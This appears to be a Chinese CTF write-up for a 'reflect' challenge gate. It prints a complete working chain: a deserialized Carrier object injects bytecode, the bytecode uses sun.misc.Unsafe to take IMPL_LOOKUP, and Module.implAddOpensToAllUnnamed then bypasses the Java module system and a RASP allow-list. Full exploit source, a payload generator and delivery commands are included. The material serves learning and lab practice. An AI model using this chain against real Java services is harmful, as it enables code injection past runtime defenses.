# reflect 门解法：模块封装、Unsafe 与 RASP 的放行缝

> 这是三道门里最绕的一门。它把 **Java 模块系统（JPMS）** 当成了关卡，还叠了一层 **RASM 运行时防护**。
> 核心矛盾：判定要反射调用一个 JDK 内部方法，而正常反射被模块系统拦死；必须先在反序列化阶段注入代码，用 Unsafe 偷出特权 Lookup 把模块临时打开。

---

## 〇、先给结论

判定代码（`ModuleGate.examine`）：

```java
public static final String INSCRIPTION = "IMPL_LOOKUP#staticFieldOffset";
public static final String TARGET      = "jdk.internal.access.SharedSecrets";
public static final String METHOD      = "getJavaLangAccess";

// 反序列化：顶层必须是 Carrier
if (!(in.readObject() instanceof Carrier)) return "not a Carrier";

// 判定：反射调 getJavaLangAccess，非 null 就点亮
Class<?> secrets = Class.forName(TARGET);
Method method = secrets.getMethod(METHOD, new Class[0]);
method.setAccessible(true);                       // ← 默认这里抛 InaccessibleObjectException
Object access = method.invoke(null, new Object[0]);
if (access != null) return Shell.submit("reflect", INSCRIPTION.getBytes(UTF_8));
```

关键在 `setAccessible(true)`：`jdk.internal.access` 是 `java.base` 的内部包，不对 unnamed module（classpath 上跑的普通类）开放，这句默认抛异常。所以**必须先在反序列化阶段把这个包打开**。

payload 的形状：一个 `Carrier` 对象，它的 `code` 字段里塞一段编译好的 `Rf.class` 字节码。`Carrier.readObject` 会自动定义这个类并调它的 `open()`；`open()` 里用 Unsafe + 特权 Lookup 打开模块；回到判定层，`setAccessible` 就过了。

---

## 一、前置知识

### 1.1 JPMS：`exports` / `opens` / unnamed module

模块系统里有三种"开放"，强度递增：

| 声明 | 效果 |
|---|---|
| `exports 包` | 别的模块能访问这个包里的 **public 成员**（普通调用） |
| `exports 包 to 某模块` | 只给指定模块看——叫**限定导出** |
| `opens 包` | 别的模块能**反射**访问，包括 private，`setAccessible(true)` 才不报错 |

**`setAccessible(true)` 要的是 `opens`，光有 exports 不够**——这就是报错里 "does not opens ... to unnamed module" 的意思。"unnamed module" 就是 classpath 上跑的普通类，我们注入的 `Rf` 和 `ModuleGate` 都在这里。

本机 JDK 25 实测 `java --describe-module`：

```
jdk.unsupported:  opens sun.misc       ← 有 opens，默认可反射
java.base:        qualified exports jdk.internal.misc   to java.desktop, jdk.unsupported, ...
java.base:        qualified exports jdk.internal.access to java.desktop, java.rmi, ...
```

`sun.misc` 有 `opens`；`jdk.internal.misc` / `jdk.internal.access` 只有 `qualified exports`（那串里**没有 ALL-UNNAMED**），都不 opens。所以我们的类直接反射它们必炸。

**"为什么有的模块 open 能用有的不能用"**——答案就在这里：看模块声明里有没有 `opens 包名 to ALL-UNNAMED`。`jdk.unsupported` 是 JDK 为兼容老代码（Spring/CGLIB 那堆用 Unsafe 的库）专门留的，明确 opens 了 `sun.misc`。

### 1.2 `MethodHandles.Lookup.IMPL_LOOKUP`

JDK 内部有一个拥有**全部权限**的 Lookup 对象——`MethodHandles.Lookup.IMPL_LOOKUP`，能访问任何模块的私有成员。正常反射拿不到它（字段是 private static final，所在类不 opens）。但用 Unsafe 直接读内存偏移量可以绕过。

### 1.3 RASP：运行时插桩

服务端挂了 javaagent，用 ASM 往一批敏感方法的字节码**开头**插了一句 `SharkRasp.check(...)`。这不是黑名单，而是"调用时检查调用栈"：

- 栈全在白名单包 → 放行
- 栈在"三本书"里（有 `ModuleGate.examine`）**且**被调用的是特定几个 JDK 内部方法 → 放行
- 否则抛 `SecurityException`

### 1.4 `Carrier`：反序列化即注入

```java
public final class Carrier implements Serializable {
    private final byte[] code;

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        String name = Carrier.name(this.code);                 // 从字节码解析类名
        Class type = new Loader().define(name, this.code);     // 定义这个类
        type.getMethod("open", new Class[0]).invoke(null, new Object[0]);  // 调它的 open()
    }

    static String name(byte[] code) {
        // 解析 class 常量池，取 this_class 名字
        if (binary.indexOf(47) >= 0 || !binary.matches("[A-Za-z][A-Za-z0-9]{0,40}")) {
            throw new IllegalArgumentException("plain name only");
        }
        return binary;
    }
}
```

这是整个 inject 机制的载体：`code` 字段是一段 `.class` 字节，`readObject` 自动把它 define 成类并调 `open()`。**注入类名必须是裸名**（`Rf`，不能有包点、不能有斜杠），因为 `Carrier.name()` 有 `[A-Za-z][A-Za-z0-9]{0,40}` 的硬限制。

---

## 二、源码：RASP 的放行清单（决定构造必须满足什么）

这是本题最关键的对照表——`SharkRasp.check` 的两条放行路径：

```java
public static void check(Object receiver, String what) {
    if (trusted()) return;                                          // 路径①
    if (inBookThree() && moduleTool(receiver, what)) return;        // 路径②
    throw new SecurityException("shark-rasp: text only, refused " + what);
}
```

**被插桩的方法**（`Injector.SINKS`，注入代码里调用就会被检查）：

```
Method.invoke / Field.get、set
MethodHandles$Lookup 的 defineClass/findVirtual/findStatic/... 
jdk.internal.misc.Unsafe 和 sun.misc.Unsafe 的 getObject/defineClass/allocateInstance/...
FileInputStream.readAllBytes、Files.write*、Runtime.exec、Socket.connect、URL.openStream ...
```

**`moduleTool` 放行清单**（`inBookThree()` 为真时，即栈里有 `ModuleGate.examine`）：

```java
private static boolean moduleTool(Object receiver, String what) {
    if (receiver instanceof Method) {
        Method method = (Method)receiver;
        String owner = method.getDeclaringClass().getName();
        if ("jdk.internal.access.SharedSecrets".equals(owner)
                && "getJavaLangAccess".equals(method.getName())) {
            HIT.set(Boolean.TRUE);
            return true;
        }
        return "java.lang.invoke.MethodHandles$Lookup".equals(owner)
            || "sun.misc.Unsafe".equals(owner);
    }
    if (receiver instanceof Field) {
        Field field = (Field)receiver;
        return "sun.misc.Unsafe".equals(field.getDeclaringClass().getName())
            && "theUnsafe".equals(field.getName());
    }
    return "sun/misc/Unsafe#getObject".equals(what)
        || "java/lang/invoke/MethodHandles$Lookup#findVirtual".equals(what);
}
```

翻译成白话，注入代码里**只有这些调用被放行**：

| 调用 | 为什么放行 |
|---|---|
| `SharedSecrets.getJavaLangAccess` 的 `Method.invoke` | 题目故意留的口子（还置 HIT） |
| `MethodHandles$Lookup` 的 Method.invoke | 特权 Lookup 相关 |
| `sun.misc.Unsafe` 的 Method.invoke | 起步用的 Unsafe |
| `theUnsafe` 字段的 `Field.get` | 拿 Unsafe 实例 |
| `sun/misc/Unsafe#getObject`、`MethodHandles$Lookup#findVirtual` | 读 IMPL_LOOKUP / 转句柄 |

**别的调用一律抛 `SecurityException`**。这就是 `Rf.java` 里每一步都必须精确踩在清单上的原因——不是随便写的。

> 注意 `trusted()` 路径：服务端自己代码里的 `Method.invoke`（如 `ModuleGate.examine` 里那句、random 门 `nested` 里那句）调用栈全是白名单包，直接放行。RASP 拦的是**注入代码**发起的调用，这跟 cc 门 `SpeakNote.open()` 的 `invoke` 被拦是两种处境。

---

## 三、漏洞 → 利用：`Rf.open()` 四步

```mermaid
flowchart TD
    A[① sun.misc.Unsafe.theUnsafe<br/>起步：这个包默认 opens] --> B[② Unsafe 读<br/>MethodHandles.Lookup.IMPL_LOOKUP]
    B --> C[得到拥有全部权限的 Lookup]
    C --> D[③ impl.unreflect<br/>Module.implAddOpensToAllUnnamed]
    D --> E[把 jdk.internal.access<br/>运行时 open 给 ALL-UNNAMED]
    E --> F[回到 ModuleGate.examine<br/>setAccessible 通过 → 点亮]
```

自洽版源码 `AI-trace/c3work/Rf.java`（这是**验证过的正确版本**）：

```java
import java.lang.reflect.*;
import java.lang.invoke.*;

public class Rf {
  static Object call(Object t, String mn, Class<?>[] ts, Object... args) throws Throwable {
    return t.getClass().getMethod(mn, ts).invoke(t, args);
  }

  public static void open() throws Throwable {
    // ① 拿 Unsafe 实例（sun.misc 在 jdk.unsupported，默认 open）
    Class<?> suc = Class.forName("sun.misc.Unsafe");
    Field f = suc.getDeclaredField("theUnsafe");
    f.setAccessible(true);
    Object unsafe = f.get(null);

    // ② 用 Unsafe 读 MethodHandles.Lookup.IMPL_LOOKUP
    //    口令 IMPL_LOOKUP#staticFieldOffset 点名的就是这一步
    Field lf = MethodHandles.Lookup.class.getDeclaredField("IMPL_LOOKUP");
    long off  = (Long) call(unsafe, "staticFieldOffset", new Class<?>[]{Field.class}, lf);
    Object base = call(unsafe, "staticFieldBase", new Class<?>[]{Field.class}, lf);
    MethodHandles.Lookup impl = (MethodHandles.Lookup) call(
        unsafe, "getObject", new Class<?>[]{Object.class, long.class}, base, off);

    // ③ 用特权 Lookup 把 jdk.internal.access 开放给所有 unnamed
    Object javaBase = String.class.getModule();
    Method iam = Module.class.getDeclaredMethod("implAddOpensToAllUnnamed", String.class);
    impl.unreflect(iam).invoke(javaBase, "jdk.internal.access");
  }
}
```

### 3.1 为什么 `call()` 要用反射而不是直接调

```java
static Object call(Object t, String mn, Class<?>[] ts, Object... args) throws Throwable {
    return t.getClass().getMethod(mn, ts).invoke(t, args);
}
```

这里调 Unsafe 的方法都走 `call()`，走的是 `Method.invoke`——而 `moduleTool` 恰好对 receiver 为 `sun.misc.Unsafe` 的 Method.invoke 放行。这一步**必须踩在 RASP 的放行清单上**，不是风格选择。

### 3.2 第①步：起步包的选择（踩过坑的地方）

用 `sun.misc.Unsafe` 而不是 `jdk.internal.misc.Unsafe`：前者所在的 `jdk.unsupported` 模块明确 `opens sun.misc`，`setAccessible(true)` 默认就过；后者在 `java.base`，默认 `InaccessibleObjectException`。

**本机实测对比**（JDK 25）：

| 起步 | 结果 |
|---|---|
| `sun.misc.Unsafe.theUnsafe` 的 `setAccessible` | ✅ 默认成功 |
| `jdk.internal.misc.Unsafe.theUnsafe` 的 `setAccessible` | ❌ 默认失败，要 `--add-opens` 才过 |
| `SharedSecrets.getJavaLangAccess` 的 `setAccessible` | ❌ 默认失败，要 `--add-opens` 才过 |

### 3.3 第②步：偷特权 Lookup

`IMPL_LOOKUP` 是 private static final，正常反射拿不到。用 Unsafe 绕过：先算字段在对象里的偏移量和基址（`staticFieldOffset` / `staticFieldBase`），再从那块内存把值读出来（`getObject`）。三步对应口令里的 `IMPL_LOOKUP#staticFieldOffset`，还有没写进口令的 `staticFieldBase` 和 `getObject`。

### 3.4 第③步：运行时开门

```java
Object javaBase = String.class.getModule();                    // java.base 模块
Method iam = Module.class.getDeclaredMethod("implAddOpensToAllUnnamed", String.class);
impl.unreflect(iam).invoke(javaBase, "jdk.internal.access");
```

逐句拆：

- `String.class.getModule()` 拿 `java.base` 的 Module 对象——用 String 是因为它铁定在 java.base 里。
- `getDeclaredMethod("implAddOpensToAllUnnamed", String.class)` 取 `Module` 类的私有方法；这是 JDK 内部方法，作用是"把本模块的某个包 open 给所有 unnamed module"。参数是包名字符串。
- `impl.unreflect(iam)` 用特权 Lookup 把私有 Method 转成不受模块检查的 `MethodHandle`，再 `invoke` 执行。用 `unreflect` 而不是普通 `iam.invoke`，是因为后者要 `setAccessible`、会撞模块墙。

**"运行时"** 是关键词：程序跑起来后动态开门，不需要重启加 `--add-opens`。这正是题目的考点——不给你启动参数，你得自己从代码里把门打开。执行完这句，`jdk.internal.access` 对 unnamed 开放，回到 `ModuleGate.examine` 那句 `setAccessible(true)` 就过了。

这一节是整道题的核心考点，下面把两个最容易被问到的点展开：**"公开给 unnamed"到底改了什么**，以及**"用 Unsafe 偷 Lookup 再 unreflect"为什么能绕过模块检查**。

#### 3.4.1 "公开给 unnamed"的实质：改一张表

先说 unnamed module 是谁。Java 9+ 每个类都归属某个模块：写了 `module-info.java` 放 module path 的是 named module；没声明、从 classpath 加载的，JVM 统一塞进一个特殊模块——**unnamed module**。每个 ClassLoader 只有一个，所有 classpath 类共享。我们注入的 `Rf`、服务端的 `ModuleGate`、c3p0 那些类全在里面。所以"公开给 ALL-UNNAMED"这个通配标记，把判定代码和注入代码一起覆盖了——这就是"公开给 unnamed 就够了"的全部原因。

`java.base` 的 Module 对象内部维护着形如 `Map<包名, Set<模块>>` 的映射表，记录"哪个包对哪些模块开放"。`setAccessible(true)` 时 JDK 大致查三样：

| 检查 | 内容 | 本题结果 |
|---|---|---|
| 读边 | caller 模块能否读 declaringClass 模块 | unnamed 默认读所有模块 → 过 |
| export | 目标包是否 `exports` 给 caller | 只对 `java.desktop`/`java.rmi` 等限定导出 → 不命中 |
| **open** | 目标包是否 `opens` 给 caller | **完全没有** → 抛 `InaccessibleObjectException` |

注意第三条：`setAccessible` 是要压制访问检查，光有 `exports`（普通 public 调用够用）不够，必须 `opens`。这就是报错文字是 "does not open ... to unnamed module" 的原因。

`implAddOpensToAllUnnamed` 做的事，等价于在 opens 那张表里加一行：

```java
// 概念示意，非真实源码
javaBase.opens.put("jdk.internal.access", ALL_UNNAMED);
```

`ALL_UNNAMED` 是通配标记：任何 unnamed module 来查"这个包有没有 open 给我"，都算命中。三个细节别漏：

1. **传的是包名不是类名**：参数是 `"jdk.internal.access"`，改的是整个包的开放状态，包里 `SharedSecrets` 等所有类一起开放。
2. **只加 opens 不加 exports**：因为 `setAccessible` 要的就是 open，加错表没用。
3. **只对当前 JVM 生效**：进程重启就没了，不改靶机配置——这是它比改启动参数隐蔽的原因。

所以这一句等价于运行时的 `--add-opens java.base/jdk.internal.access=ALL-UNNAMED`。后者是 JVM 启动时静态塞记录，前者是运行时调同一个私有方法改同一张表，效果一样、时机不同。

#### 3.4.2 权限链：Unsafe → IMPL_LOOKUP → unreflect → invoke

先纠正一个说法：MethodHandle 不是天生"不受模块检查"，而是**检查在 `unreflect` 那一刻用 IMPL_LOOKUP 的权限做完了，之后 `invoke` 不再重复检查**。抓住这个时间点，整条链就通了。

**Lookup 是凭证，不是工具。** `MethodHandles.Lookup` 有两个身份：工厂（能生产 MethodHandle）和凭证（自带 `lookupModes` 权限位）。关键在后者——权限**跟着 Lookup 对象走，不跟着调用者走**，这是能力模型（capability-based）。普通代码 `MethodHandles.lookup()` 的权限只覆盖自己这个类；`IMPL_LOOKUP` 是 JDK 内部的 `ALL_MODES` 全权限 Lookup，归属类在 `java.base`，能访问任何模块的私有成员。它是一张万能通行证。

**为什么叫"偷"。** `IMPL_LOOKUP` 是 `private static final`，所在类 `java.lang.invoke.MethodHandles$Lookup` 在 `java.lang.invoke` 包、不 open 给 unnamed，`setAccessible(true)` 必炸。所以走 Unsafe 直接读内存（`Rf.java` 第 17–20 行），三件套：

```java
Field lf = MethodHandles.Lookup.class.getDeclaredField("IMPL_LOOKUP");
long off  = call(unsafe, "staticFieldOffset", ...);   // ① 字段的字节偏移
Object base = call(unsafe, "staticFieldBase", ...);    // ② 字段的基对象
Lookup impl = (Lookup) call(unsafe, "getObject", ..., base, off);  // ③ 从 base+off 读引用
```

JVM 里 static 字段的存储地址 = 基址 + 偏移。Unsafe 绕过 `AccessibleObject` 整条检查链，直接解引用 `*(Object**)(base + off)`，把那个唯一的 IMPL_LOOKUP 引用读出来。"偷"不是复制权限，是**把凭证本身的引用弄到手**——拿到引用就等于拿到能力。

**`unreflect` 才是权限消费点。** 对比两条路：

| | 普通反射 `iam.invoke(...)` | `impl.unreflect(iam).invoke(...)` |
|---|---|---|
| 谁被检查 | 调用者（unnamed） | 传入的 Lookup（IMPL_LOOKUP） |
| 检查时机 | 每次 invoke 都查 | 只在 unreflect 时查一次 |
| 结果 | `java.lang` 不 open → 拒绝 | 全权限 → 通过 |

`iam` 是 `Module` 的私有方法：直接 `invoke` 每次都要问"调用者能访问吗"——不能；先 `setAccessible(true)` 又撞模块墙——死循环。`unreflect(iam)` 换个问法："**这个 Lookup** 能访问吗？"——IMPL_LOOKUP 全权限，能，于是生成一个已鉴权的 MethodHandle。打个比方：普通反射是每次进门查身份证，MethodHandle 是验一次发通行证、以后刷证直接进。

最后 `invoke(javaBase, "jdk.internal.access")` 只做参数类型匹配、不做访问检查，执行的就是往 opens 表加一行，和 3.4.1 接上。

**一个容易忽略的细节**：第 18–20 行调 Unsafe 都走 `call()` 反射包装，而不是直接写 `unsafe.getObject(...)`——这不是风格选择，是为了让 RASP 看到的是 receiver 为 `sun.misc.Unsafe` 的 `Method.invoke`，踩在放行清单上。而 `unreflect` 和 MethodHandle 的 `invoke` 是直接调的，没走 `call()`。

#### 3.4.3 实测与推断的边界

- 方法名、参数、调用顺序来自源码 `AI-trace/c3work/Rf.java`。
- "open() 执行前后 `getJavaLangAccess` 的 `setAccessible` 从失败变成功"是本机实测（见第五节）。
- exports/opens 映射表、Lookup 权限位、`unreflect` 鉴权时机、Unsafe 内存模型都是 JDK 公开机制，不是从靶机 dump 出来的。
- 靶机 RASP 那一层仍未实测，不把推断当结论。

---

## 四、生成器：把字节码塞进 Carrier

你的 `Gen.java`（`time_blind_injection/codes/Gen.java`）就是 reflect 的生成器，不用另造：

```java
byte[] code = Files.readAllBytes(Paths.get(args[0]));     // 读 class 字节
Object obj = new ctf.blueshark.book.Carrier(code);        // 塞进 Carrier
ByteArrayOutputStream bos = new ByteArrayOutputStream();
try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
    oos.writeObject(obj);
}
System.out.println(java.util.Base64.getEncoder().encodeToString(bos.toByteArray()));
```

它吃 `args[0]`——给哪个 class 文件就包哪个。整条链的位置：

```mermaid
flowchart LR
    A[Rf.java<br/>编译成 Rf.class] --> B[Gen 读字节码]
    B --> C[new Carrier code]
    C --> D[序列化 → base64]
    D --> E[POST 到 reflect 门]
    E --> F[服务端 Carrier.readObject<br/>define Rf + 调 open]
    F --> G[open 打开模块]
    G --> H[ModuleGate 判定通过 → 点亮]
```

---

## 五、本机实测：这条链到底通不通

**本机实验**（`/tmp/rfchain`），把 `Rf.java` 跑一遍：

```text
before open(): FAIL InaccessibleObjectException
               module java.base does not "exports jdk.internal.access" to unnamed module
open() returned OK
after  open(): setAccessible OK -> java.lang.System$1@4dd8dc3
```

**结论：`open()` 确实把门打开了**——执行前后 `getJavaLangAccess` 的 `setAccessible` 从失败变成成功。链本身在 JDK 25 上是对的。

同时核对了 RASP 的 `moduleTool` 放行清单：`Rf.open()` 里的每一步（`theUnsafe` 的 Field.get、`staticFieldOffset`/`staticFieldBase`/`getObject` 的 Method.invoke、`unreflect`）都在放行名单里，理论上不该被拦。

---

## 六、编译与投递

```bash
cd ~/web/小蓝鲨的挑战
mkdir -p refl/classes
javac -d refl/classes Rf.java                                          # 编译注入类
javac -d refl/classes source_codes/reflect/ctf/blueshark/book/Carrier.java  # 本地 Carrier
javac -cp "$PWD/refl/classes" -d refl/classes Gen.java                 # 生成器
java -cp "$PWD/refl/classes" Gen Rf.class > payload_reflect.txt        # 生成 payload
```

> `Carrier.name()` 要求裸类名，`Rf` 符合；`Gen` 吃 `args[0]`，所以是 `Gen Rf.class`（不是 `Gen` 后跟别的）。

**验证嵌进去的字节码对不对**（生成后检查）：

```bash
base64 -d payload_reflect.txt | strings | grep -E 'sun\.misc\.Unsafe|jdk\.internal\.access\.SharedSecrets|implAddOpensToAllUnnamed'
```

- 三行都出现 → 对。
- 缺任何一行 → 回到编译那步重来。

投递与判据同前：POST 到 reflect 门的 `/`，`b64` 参数，303 正常，首页 `tome reflect got` + 已点亮即成功。

---

## 七、知识点清单

1. **JPMS**：`exports` / `exports to` / `opens` 的区别；`setAccessible` 要的是 `opens` 不是 exports
2. **unnamed module**：classpath 上的普通类所在的模块；JDK 内部包默认不对它开放
3. **`sun.misc` vs `jdk.internal.*`**：前者被 `jdk.unsupported` 明确 opens，是反射的合法起点
4. **`MethodHandles.Lookup.IMPL_LOOKUP`**：JDK 的最高权限 Lookup，用 Unsafe 靠字段偏移偷出来
5. **`Module.implAddOpensToAllUnnamed`**：运行时把包 open 给所有 unnamed，绕开启动参数
6. **`unreflect`**：特权 Lookup 把私有 Method 转成 MethodHandle，跳过模块检查
7. **`Carrier` 注入**：`readObject` 自动 defineClass + 调 `open()`；注入类名必须裸名（`[A-Za-z][A-Za-z0-9]{0,40}`）
8. **RASP 的放行缝**：`trusted()` 全白名单放行；`moduleTool()` 对少数 JDK 内部方法放行——构造必须精确踩在清单上
9. **实测与推测的区分**：本机证明"链能开门"，靶机 RASP 那一层运行时插桩
